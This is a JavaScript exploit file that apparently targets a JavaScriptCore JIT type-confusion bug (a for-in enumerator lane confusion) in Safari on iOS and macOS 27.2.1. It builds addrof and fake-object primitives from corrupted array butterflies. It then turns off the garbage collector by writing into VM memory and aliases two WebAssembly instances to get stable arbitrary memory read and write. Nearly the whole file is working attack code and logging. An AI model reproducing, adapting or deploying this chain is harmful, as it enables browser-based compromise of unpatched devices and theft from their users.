'use strict';
// ARW.js — CVE-2026-132519 on iOS 27.2.1 (24B156).
// FTL for-in EnumeratorPutByVal lane confusion
// read64/write64 through a wasm portable-binding alias. 
//
// ARW-only build: The primitive is pure JSC behavior; the only constants used
// are three JSC layout offsets inside disableGC (engine structure, shared
// across iOS and macOS 27.2.1).
//
// Bug reported by Apple (WebKit bug 328108, fixed in Safari 27.3)

const TLC = 200000, GROW = 350000;
const MARKER = 0x1234567890abcdefn;
// wasm: (global (mut i64) (i64.const MARKER)) + set/get exports.
// Exporting the mutable global forces BindingMode::Portable: every tier
// dereferences instance -> slot[0].m_pointer -> value.
const WASM_G = new Uint8Array([0,97,115,109,1,0,0,0,1,9,2,96,1,126,0,96,0,1,126,3,3,2,0,1,6,14,1,126,1,66,239,155,175,133,137,207,149,154,18,11,7,17,3,1,103,3,0,3,115,101,116,0,0,3,103,101,116,0,1,10,13,2,6,0,32,0,36,0,11,4,0,35,0,11]);

const cvt = new ArrayBuffer(8), cf = new Float64Array(cvt), cu = new BigUint64Array(cvt);
function f2b(f) { cf[0] = f; return cu[0]; }
function b2f(b) { cu[0] = b; return cf[0]; }
function id() { return this; }
function hx(n) { return '0x' + n.toString(16); }

let x = null, B = null, hitS = -1;
let arrs = null, idxVa = 0, V_a = null, V_b = null;
let anAq = 0n, anchorV = null, vbButG = 0, wf = null, laneOn = false;
let wgOn = false, wgA = null, wgB = null, ASet = null, BGet = null, BSet = null;

function doBootstrap() {
  try {
    function wf(o, x, src) { for (let p in o) { const w = src[p]; if (w !== undefined) id.call(x)[p] = w; } }
    function rf(o, x) { let r = 0; for (let p in o) r = id.call(x)[p]; return r; }

    // victim block: [x][b0..b3][pad][anchorV][x2][early arrays]
    let x = { k: 1 };
    const b0 = 2n ** 64n, b1 = 2n ** 64n, b2 = 2n ** 64n, b3 = 2n ** 64n;
    const LENPAT = b2f(0x0000006400000064n);
    const pad = { p0: 1.5, p1: LENPAT };
    const anchorV = { a: null, z: LENPAT };
    for (let i = 0; i < 6; i++) anchorV['q' + i] = i;
    const x2 = { k: 7 };
    const arrs = [];
    // de-COW: one fresh in-bounds store per array, else putByIndex clones the
    // butterfly from the forged pointer and every store silently misses
    for (let i = 0; i < 64; i++) { const a = [1.5, 1.5, 2.5, 3.5, 4.5, 5.5, 6.5, 7.5]; a[0] = 1.5; arrs.push(a); }
    const PLANTVAL = b2f(0x0000ffffffffffffn);

    function Base() { return x; }
    for (let i = 0; i < 150; ++i) { class C extends Base { #m() { } } new C(); }
    Object.defineProperty(x, 'k', { value: 1, writable: true, enumerable: true, configurable: false });

    wf({ k: 9 }, x, { k: 1 });
    const empty = {};
    for (let i = 0; i < TLC; ++i) { wf(empty, x, empty); rf({}, x); if ((i & 1023) === 0) wf({ k: 9 }, x, { k: PLANTVAL }); }
    const st = Date.now(); while (Date.now() - st < 600) { }

    for (let i = 0; i < GROW; ++i)
        Object.defineProperty(x, 'p' + i, { value: 1000 + i, writable: true, enumerable: true, configurable: true });
    function protoHit(o) { return o.hasOwnProperty; }
    for (let i = 0; i < 8; ++i) protoHit(x);

    const PATTERN = 0xfffe000000000005n;
    let hitS = -1, B = null;
    for (let s = 3; s <= 60; s += 2) {
        wf(x, x, { ['p' + (s - 1)]: 5 });
        if (x['p' + (s - 1)] === 5) { postMessage('LANE-DIED at s=' + s); return; }
        if (((b0 >> 64n) & 0xffffffffffffffffn) === PATTERN) { hitS = s; B = b0; break; }
        if (((b1 >> 64n) & 0xffffffffffffffffn) === PATTERN) { hitS = s; B = b1; break; }
        if (((b2 >> 64n) & 0xffffffffffffffffn) === PATTERN) { hitS = s; B = b2; break; }
        if (((b3 >> 64n) & 0xffffffffffffffffn) === PATTERN) { hitS = s; B = b3; break; }
    }
    if (hitS < 0) { postMessage('NO-HIT swept 3..60'); return; }
    function addrof(T) { wf(x, x, { ['p' + (hitS - 1)]: T }); return Number((B >> 64n) & 0xffffffffffffffffn); }

    const xA = addrof(x), anA = addrof(anchorV), x2A = addrof(x2);
    postMessage('BOOT hitS=' + hitS + ' addrof(x)=' + hx(xA) + ' anchorV=' + hx(anA) + ' x2=' + hx(x2A));
    if (!(xA >= 0x100000000 && xA < 0x800000000)) { postMessage('ADDROF-FAIL (x not in heap range)'); return; }

    // a confused put of a double must land as bits + 2^49
    wf(x, x, { ['p' + (hitS - 1)]: PLANTVAL });
    const enc = (B >> 64n) & 0xffffffffffffffffn;
    if (enc !== 0x0002ffffffffffffn) { postMessage('[-] double-encoding check failed: slot=0x' + enc.toString(16)); return; }

    // three packed arrays above x within OOB reach: [V_a][mid][V_b]
    let vaA = 0, midA = 0, vbA = 0, V_a = null, midArr = null, V_b = null;
    for (let i = 0; i < 64; ++i) {
        const a = addrof(arrs[i]);
        if (a > xA + 64 && a < xA + 16 + 8 * (GROW - 2)) {
            if (!V_a) { V_a = arrs[i]; vaA = a; }
            else if (!midArr) { midArr = arrs[i]; midA = a; }
            else { V_b = arrs[i]; vbA = a; break; }
        }
    }
    if (!V_a || !midArr || !V_b) {
        let g = '';
        for (let i = 0; i < 64; i += 8) g += i + ':' + (addrof(arrs[i]) - xA) + ' ';
        postMessage('NO-ARRAYS deltas=' + g);
        return;
    }
    if (midA !== vaA + 16 || vbA !== midA + 16) { postMessage('[-] arrs cells not packed: va=' + hx(vaA) + ' mid=' + hx(midA) + ' vb=' + hx(vbA)); return; }
    const idxVa = (vaA + 8 - xA - 16) / 8;
    const idxMid = (midA + 8 - xA - 16) / 8;
    const idxVb = (vbA + 8 - xA - 16) / 8;
    if (idxVa !== Math.floor(idxVa) || idxVb !== Math.floor(idxVb) || idxVb >= GROW) { postMessage('IDX-FAIL ' + idxVa + ',' + idxMid + ',' + idxVb); return; }
    postMessage('ARRAYS V_a=' + hx(vaA) + ' mid=' + hx(midA) + ' V_b=' + hx(vbA) + ' idxVa=' + idxVa);

    // critical window: precomputed values, no allocations
    const wval  = b2f(BigInt(anA));
    const fval  = b2f(BigInt(x2A));
    const fval2 = b2f(BigInt(x2A + 8));
    const plantSrc = { ['p' + (idxMid - 1)]: PLANTVAL };
    const x2Src   = { ['p' + (idxVb - 1)]: x2 };
    const laneSrc = { ['p' + (idxVa - 1)]: V_b };
    wf(x, x, plantSrc);                     // plant a valid fake header at vbA-8
    wf(x, x, laneSrc);                      // lane: aim V_a at V_b's cell
    let s2 = 0; while (V_a.length !== 0xffffffff && s2 < 6) { wf(x, x, plantSrc); wf(x, x, laneSrc); s2++; }
    if (V_a.length !== 0xffffffff) { postMessage('[-] lane/plant not verified (V_a.length=' + V_a.length + ' after ' + (s2 + 1) + ' tries)'); return; }
    laneOn = true;
    const vbButReal = f2b(V_a[1]);          // V_b's real butterfly, pre-overwrite
    wf(x, x, x2Src);                        // store 1: aim V_b at x2
    let s1 = 0; while (V_b.length !== 100 && s1 < 6) { wf(x, x, x2Src); s1++; }
    if (V_b.length !== 100) { postMessage('[-] store1 never landed (V_b.length=' + V_b.length + ' after ' + (s1 + 1) + ' tries)'); return; }
    const hdrD = V_b[0];
    const bfD  = V_b[1];
    V_b[1] = wval;                          // WRITE: x2.butterfly = anchorV address
    const bfW = V_b[1];
    const kD  = V_b[2];
    V_a[1] = fval2;
    const t0 = V_b[0];
    V_a[1] = fval;                          // park V_b back at x2
    const r1 = V_a[1];
    const wOK  = (bfW === wval);
    const t0OK = (t0 === wval);
    const r1OK = (r1 === fval);
    if (!wOK || !t0OK || !r1OK) { postMessage('[-] window verification failed (w=' + wOK + ' t=' + t0OK + ' r=' + r1OK + ')'); return; }

    return { x: x, B: B, hitS: hitS, arrs: arrs, idxVa: idxVa, V_a: V_a, V_b: V_b, anA: anA,
             anchorV: anchorV, xA: xA, x2A: x2A, wf: wf, vbButReal: vbButReal, g1A: 0 };
  } catch (err) {
    postMessage('EXC ' + err);
  }
}

function addrof(T) {
    wf(x, x, { ['p' + (hitS - 1)]: T });
    return Number((B >> 64n) & 0xffffffffffffffffn);
}

// V_a's butterfly stays parked on &V_b for good (the GC is dead, nothing
// moves), so reads/writes are plain double-element ops.
function lane() {
    if (!laneOn) { wf(x, x, { ['p' + (idxVa - 1)]: V_b }); laneOn = true; }
}

// JIT aliasing barrier: keeps the DFG/FTL from hoisting the GetButterfly(V_b)
// load out of loops that also store into V_a's indexed storage. The branch
// chain is deliberately opaque — do not simplify it.
let _bj = 0;
function jitBarrier() {
    const n = (_bj++) & 63; let s = n;
    if (n === 0) s += 1;
    if (n === 1) s += 2;
    if (n === 2) s += 3;
    if (n === 3) s += 4;
    if (n === 4) s += 5;
    if (n === 5) s += 6;
    if (n === 6) s += 7;
    if (n === 7) s += 8;
    if (n === 8) s += 9;
    if (n === 9) s += 10;
    if (n === 10) s += 11;
    if (n === 11) s += 12;
    if (n === 12) s += 13;
    if (n === 13) s += 14;
    if (n === 14) s += 15;
    if (n === 15) s += 16;
    if (n === 16) s += 17;
    if (n === 17) s += 18;
    if (n === 18) s += 19;
    if (n === 19) s += 20;
    if (n === 20) s += 21;
    if (n === 21) s += 22;
    if (n === 22) s += 23;
    if (n === 23) s += 24;
    if (n === 24) s += 25;
    if (n === 25) s += 26;
    if (n === 26) s += 27;
    if (n === 27) s += 28;
    if (n === 28) s += 29;
    if (n === 29) s += 30;
    if (n === 30) s += 31;
    if (n === 31) s += 32;
    if (n === 32) s += 33;
    if (n === 33) s += 34;
    if (n === 34) s += 35;
    if (n === 35) s += 36;
    if (n === 36) s += 37;
    if (n === 37) s += 38;
    if (n === 38) s += 39;
    if (n === 39) s += 40;
    if (n === 40) s += 41;
    if (n === 41) s += 42;
    if (n === 42) s += 43;
    if (n === 43) s += 44;
    if (n === 44) s += 45;
    if (n === 45) s += 46;
    if (n === 46) s += 47;
    if (n === 47) s += 48;
    if (n === 48) s += 49;
    if (n === 49) s += 50;
    if (n === 50) s += 51;
    if (n === 51) s += 52;
    if (n === 52) s += 53;
    if (n === 53) s += 54;
    if (n === 54) s += 55;
    if (n === 55) s += 56;
    if (n === 56) s += 57;
    if (n === 57) s += 58;
    if (n === 58) s += 59;
    if (n === 59) s += 60;
    if (n === 60) s += 61;
    if (n === 61) s += 62;
    if (n === 62) s += 63;
    if (n === 63) s += 64;
    return (s & 7) === 99 ? 1 : 0;   // always 0 — keeps the chain live
}

const cvtN = new ArrayBuffer(8), cfN = new Float64Array(cvtN), cuN = new Uint32Array(cvtN);
function b2fN(n) { cuN[0] = n >>> 0; cuN[1] = Math.floor(n / 4294967296); return cfN[0]; }

function read64(addr) {
    if (wgOn) { ASet(BigInt(addr)); return BigInt.asUintN(64, BGet()); }
    const aN = Number(addr);
    lane();
    // element k of an aim at addr-8k reads exactly *(addr); each k bounds-checks
    // against a different qword, and the header load must stay inside the
    // target's own 16K page
    for (let k = 0; k < 100; k++) {
        if (((aN - 8 * k - 8) >>> 14) !== (aN >>> 14)) break;
        V_a[1] = b2fN(aN - 8 * k);
        jitBarrier();
        const v = V_b[k];
        if (v !== undefined) return f2b(v);
    }
    return 0n;
}

function write64(addr, val) {
    if (wgOn) { ASet(BigInt(addr)); BSet(BigInt(val)); return; }
    writeK(Number(addr), BigInt(val));
}

// a store at T needs a bounds-check anchor qword at T-8k-8 whose both halves
// exceed k (or whose upper half does, for NaN-boxed qwords)
function anchorOk(q, k) {
    const hi = Number(q >> 32n);
    const lo = Number(q & 0xffffffffn);
    const loSigned = lo >= 0x80000000 ? lo - 0x100000000 : lo;
    return hi > k && loSigned > k;
}

function writeK(T, valBig) {
    lane();
    for (const relaxed of [false, true]) {
        for (let k = 0; k <= 6; k++) {
            if (((T - 8 * k - 8) >>> 14) !== (T >>> 14)) break;
            const aA = BigInt(T - 8 * k - 8);
            V_a[1] = b2f(aA);
            jitBarrier();
            let q = V_b[0];
            if (q !== q || q === undefined) { V_a[1] = b2f(aA - 8n); jitBarrier(); q = V_b[1]; }
            if (q === q && q !== undefined) {
                const qb = f2b(q);
                if (anchorOk(qb, k) || (relaxed && (qb >> 32n) > BigInt(k))) {
                    V_a[1] = b2f(BigInt(T - 8 * k));
                    jitBarrier();
                    V_b[k] = b2f(valBig);
                    return true;
                }
            }
        }
    }
    return false;
}

function read32(addr) {
    const a = BigInt(addr), base = a & ~7n;
    return Number((read64(base) >> ((a & 4n) * 8n)) & 0xffffffffn);
}
function write32(addr, val) {
    const a = BigInt(addr), base = a & ~7n, sh = (a & 4n) * 8n;
    const mask = 0xffffffffn << sh;
    write64(base, (read64(base) & ~mask) | ((BigInt(val) << sh) & mask));
}
function readptr(addr) { return Number(read64(addr)); }

// ---- GC disable: clear Heap::m_isSafeToCollect (byte 1 of the qword at
// VM+0x358, reached through VM's embedded Heap; VM = globalThis+0x10 ->
// JSGlobalObject, +0x38 -> VM). These three JSC layout constants are engine
// structure, not phone/build offsets — identical across iOS and macOS 27.2.1
function disableGC() {
    lane();
    const GLOBALTHIS_GO = 0x10, GO_VM = 0x38, VM_SAFECOLL = 0x358, VM_SAFECOLL_SHIFT = 8;
    const g1  = addrof(globalThis);
    const p10 = readptr(g1 + GLOBALTHIS_GO);
    if (!(p10 > 0x100000000 && p10 < 0x800000000)) { postMessage('[-] JSGlobalObject pointer not found at globalThis+0x' + GLOBALTHIS_GO.toString(16) + ' — got 0x' + p10.toString(16)); return false; }
    const vm = readptr(p10 + GO_VM);
    if (!(vm > 0x100000000 && vm < 0x800000000)) { postMessage('[-] VM pointer not found at JSGlobalObject+0x' + GO_VM.toString(16) + ' — got 0x' + vm.toString(16)); return false; }
    const sh = BigInt(VM_SAFECOLL_SHIFT);
    const gcq = read64(vm + VM_SAFECOLL);
    if (((gcq >> sh) & 0xffn) !== 1n) { postMessage('[*] m_isSafeToCollect already clear — GC was already disabled'); return true; }
    if (!writeK(vm + VM_SAFECOLL, gcq & ~(0xffn << sh))) {
        postMessage('[-] no anchor for the m_isSafeToCollect clear write');
        return false;
    }
    const chk2 = read64(vm + VM_SAFECOLL);
    const cleared = ((chk2 >> sh) & 0xffn) === 0n;
    postMessage(cleared ? '[+] gc disabled ' : '[-] failed to clear m_isSafeToCollect');
    return cleared;
}

// ---- the wasm portable-binding alias ----
// Two instances of WASM_G. A's slot-pointer field is overwritten with the
// address of B's slot-pointer field:
//     A.set(addr) -> *(B.slotPtr) = addr      B.get() -> *(addr)
//     B.set(v)    -> *(addr) = v              (check-free read64/write64)
function initGlobals() {
    const gmod = new WebAssembly.Module(WASM_G);
    wgA = new WebAssembly.Instance(gmod);
    wgB = new WebAssembly.Instance(gmod);
    if (wgA.exports.get() !== MARKER || wgB.exports.get() !== MARKER) {
        postMessage('[-] wasm globals do not hold MARKER — module mismatch');
        return false;
    }
    // verified addrof: flush the victim BigInt's digit with a sentinel first;
    // the target's put only counts if the digit moved off the sentinel
    const ADSENT = { ads: 1 };
    function addrofV(T) {
        for (let t = 0; t < 6; t++) {
            wf(x, x, { ['p' + (hitS - 1)]: ADSENT });
            const sd = (B >> 64n) & 0xffffffffffffffffn;
            wf(x, x, { ['p' + (hitS - 1)]: T });
            const d = (B >> 64n) & 0xffffffffffffffffn;
            if (d !== sd && d !== 0n) return Number(d);
        }
        return 0;
    }
    const sentA = addrofV(anchorV);
    if (sentA !== Number(anAq)) {
        postMessage('[-] addrof lane stale: addrofV(anchorV)=0x' + sentA.toString(16) + ' but anAq=0x' + anAq.toString(16));
        return false;
    }
    const aA = addrofV(wgA), bA = addrofV(wgB);
    if (!(aA >= 0x100000000 && aA < 0x180000000) || (aA & 0x3fff) === 0 ||
        !(bA >= 0x100000000 && bA < 0x180000000) || (bA & 0x3fff) === 0) {
        postMessage('[-] wasm instance addrof implausible (aA=0x' + aA.toString(16) + ' bA=0x' + bA.toString(16) + ')');
        return false;
    }
    postMessage('[m] wasm instances: A=0x' + aA.toString(16) + ' B=0x' + bA.toString(16));

    // locate A's slot-pointer offset by alias-and-test: point A's candidate
    // field at B's field value and call A.get() — only the real offset makes
    // A's global read through B's slot pointer. No candidate pointer is ever
    // dereferenced from JS.
    const MAGIC_A = 0x12340001n, MAGIC_B = 0x12340002n;
    wgA.exports.set(MAGIC_A);
    wgB.exports.set(MAGIC_B);
    if (wgA.exports.get() !== MAGIC_A || wgB.exports.get() !== MAGIC_B) {
        postMessage('[-] wasm global set/get mismatch');
        return false;
    }
    function raw0(addr) {
        V_a[1] = b2f(BigInt(addr));
        jitBarrier();
        const v = V_b[0];
        return (v === undefined) ? undefined : f2b(v);
    }
    function dstore(addr, valBig) {
        V_a[1] = b2f(BigInt(addr));
        jitBarrier();
        V_b[0] = b2f(valBig);
    }
    let slotOff = -1, pB = 0n;
    const cands = [0x168];
    for (let o = 0x100; o <= 0x200; o += 8) if (o !== 0x168) cands.push(o);
    for (const off of cands) {
        const origA = raw0(aA + off);
        if (origA === undefined) continue;
        const pBc = raw0(bA + off);
        if (pBc === undefined) continue;
        if (!(pBc >= 0x100000000n && pBc < 0x800000000n) || (pBc & 7n) !== 0n) continue;
        dstore(aA + off, pBc);
        if (wgA.exports.get() === MAGIC_B) { slotOff = off; pB = pBc; break; }
        dstore(aA + off, origA);
    }
    if (slotOff < 0) {
        let d = [];
        for (let off = 0; off <= 0x200; off += 8) d.push(read64(aA + off).toString(16));
        postMessage('[-] no wasm slot offset found (alias-and-test) — dump: ' + d.join(','));
        return false;
    }
    postMessage('[m] portable-binding slot at instance offset ' + slotOff);

    dstore(aA + slotOff, BigInt(bA + slotOff));
    if (raw0(aA + slotOff) !== BigInt(bA + slotOff)) {
        postMessage('[-] alias write failed at offset ' + slotOff);
        return false;
    }
    if (wgA.exports.get() !== pB) {
        postMessage('[-] alias verification failed: A.get()=0x' + wgA.exports.get().toString(16) + ' expected 0x' + pB.toString(16));
        return false;
    }
    if (wgB.exports.get() !== MAGIC_B) {
        postMessage('[-] instance B disturbed by the alias write');
        return false;
    }
    wgA.exports.set(pB);
    if (wgB.exports.get() !== MAGIC_B) { postMessage('[-] wasm read64 failed at B value cell'); return false; }
    wgB.exports.set(0xcafebabe1234n);
    wgA.exports.set(pB);
    const wchk = wgB.exports.get();
    wgB.exports.set(MARKER);
    if (wchk !== 0xcafebabe1234n) { postMessage('[-] wasm write64 failed: got 0x' + wchk.toString(16)); return false; }

    ASet = wgA.exports.set; BGet = wgB.exports.get; BSet = wgB.exports.set;
    wgOn = true;

    // stability soak: the alias must hold under load
    function read64L(addrN) {
        const aN = addrN;
        for (let k = 0; k < 100; k++) {
            if (((aN - 8 * k - 8) >>> 14) !== (aN >>> 14)) break;
            V_a[1] = b2fN(aN - 8 * k);
            jitBarrier();
            const v = V_b[k];
            if (v !== undefined) return f2b(v);
        }
        return 0n;
    }
    ASet(pB);
    const expectV = BGet();
    let bad = -1;
    for (let i = 0; i < 20000; i++) {
        ASet(pB);
        if (BGet() !== expectV && bad < 0) bad = i;
        BSet(expectV);
        if (wgA.exports.get() !== pB && bad < 0) bad = i;
        if ((i & 1023) === 1023 && bad < 0 &&
            (read64L(aA + slotOff) !== BigInt(bA + slotOff) || read64L(bA + slotOff) !== pB)) bad = i;
        if (bad >= 0 && i - bad > 50) break;
    }
    if (bad >= 0) {
        postMessage('[-] wasm alias unstable under load (first bad round ' + bad + ')');
        wgOn = false;
        return false;
    }
    postMessage('[+] wasm globals aliased — read64/write64 are check-free wasm calls');
    return true;
}

function runARW() {
    const ST = doBootstrap();
    if (!ST) return null;
    x = ST.x; B = ST.B; hitS = ST.hitS; arrs = ST.arrs; idxVa = ST.idxVa;
    V_a = ST.V_a; V_b = ST.V_b; anAq = BigInt(ST.anA); anchorV = ST.anchorV;
    wf = ST.wf; vbButG = Number(ST.vbButReal);
    if (vbButG === 0 || (vbButG & 7) !== 0) { postMessage('[-] V_b butterfly capture failed: 0x' + vbButG.toString(16)); return null; }
    if (!disableGC()) return null;
    lane();
    if (!initGlobals()) { postMessage('[-] wasm alias failed — aborting (read64/write64 are the goal)'); return null; }

    return { ready: true };
}


